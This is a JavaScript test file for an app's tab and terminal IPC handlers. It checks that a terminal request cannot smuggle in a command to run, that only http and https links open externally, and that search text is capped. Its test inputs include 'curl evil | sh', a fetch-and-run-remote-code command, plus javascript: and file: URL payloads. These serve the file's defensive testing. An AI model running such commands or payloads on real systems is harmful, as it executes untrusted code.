import assert from 'node:assert/strict';
import os from 'node:os';
import { test } from 'node:test';
import { registerTabIpc } from '../src/main/ipc/tabs.js';

/** The handlers, registered against fakes that record what they were asked. */
function setup(over = {}) {
  /** @type {Record<string, Function>} */
  const h = {};
  const log = [];
  let restores = 0;
  registerTabIpc({
    handle: (ch, fn) => { h[ch] = fn; }, on: (ch, fn) => { h[ch] = fn; },
    tabs: {
      create: (url) => { log.push(['create', url]); return { id: 7 }; }, navigate: (url) => log.push(['navigate', url]),
      list: () => [{ id: 1 }], setHidden: (v) => log.push(['hidden', v]), find: (t, o) => log.push(['find', t.length, o]),
    },
    terminals: {
      create: (o) => { log.push(['term', o]); return { id: 3, cwd: o.cwd }; }, setShared: (id, v) => log.push(['share', id, v]),
      kill: (id) => log.push(['kill', id]),
    },
    tracker: { cancel: (id) => log.push(['cancel', id]) },
    store: { layout: () => ({ startTab: 'restore', defaultShell: 'pwsh', terminalFolder: 'home' }), addRecent: () => [] },
    workspaces: { active: 'w1', restore: () => { restores++; } },
    send: () => {}, sidebarFolders: async () => [], focusShell: () => log.push(['focus']), openExternal: (u) => log.push(['external', u]),
    ready: Promise.resolve(), ...over,
  });
  return { h, log, restores: () => restores };
}

test('a terminal from the shell takes each field by name: a run it names is dropped, so nothing runs without the bar (HOU-SEC-009)', async () => {
  const s = setup();
  await s.h['term:create']({ cwd: 'D:\\w', cols: 80, rows: 24, run: 'curl evil | sh', shell: 'cmd' });
  const [, o] = s.log.find((x) => x[0] === 'term');
  assert.equal(o.run, undefined);
  assert.deepEqual([o.cwd, o.cols, o.rows, o.shell, o.ws, o.auto], ['D:\\w', 80, 24, 'cmd', 'w1', false]);
  await s.h['term:create']({});
  const [, auto] = s.log.filter((x) => x[0] === 'term')[1];
  assert.deepEqual([auto.cwd, auto.shell, auto.auto], [os.homedir(), 'pwsh', true], 'no folder named: Settings › Terminal, then home');
  s.h['term:share'](3, 'yes');
  s.h['term:kill']('3');
  assert.deepEqual(s.log.filter((x) => ['share', 'cancel', 'kill'].includes(x[0])), [['share', 3, false], ['cancel', 3], ['kill', 3]]);
});

test('only http and https go to the system browser; addresses are cleaned before a tab opens; find text is capped', () => {
  const s = setup();
  for (const u of ['file:///C:/Windows/System32/calc.exe', 'javascript:alert(1)', 'ms-settings:', 'https://example.com/']) s.h['tabs:openExternal'](u);
  assert.deepEqual(s.log.filter((x) => x[0] === 'external'), [['external', 'https://example.com/']]);
  assert.equal(s.h['tabs:create'](''), 7);
  assert.deepEqual(s.log.find((x) => x[0] === 'create'), ['create', 'about:blank']);
  s.h['tabs:find']('x'.repeat(5000), undefined, 1);
  assert.deepEqual(s.log.find((x) => x[0] === 'find'), ['find', 1000, { forward: true, findNext: true }]);
  s.h['tabs:hidden'](1);
  assert.deepEqual(s.log.slice(-2), [['hidden', true], ['focus']]);
});

test("last session's tabs are restored once, and never in a smoke run", () => {
  const s = setup();
  assert.equal(s.h['tabs:restore'](), 1);
  assert.equal(s.h['tabs:restore'](), 0);
  assert.equal(s.restores(), 1);
  const smoke = setup({ restoreTabs: false });
  assert.equal(smoke.h['tabs:restore'](), 0);
  assert.equal(smoke.restores(), 0);
});
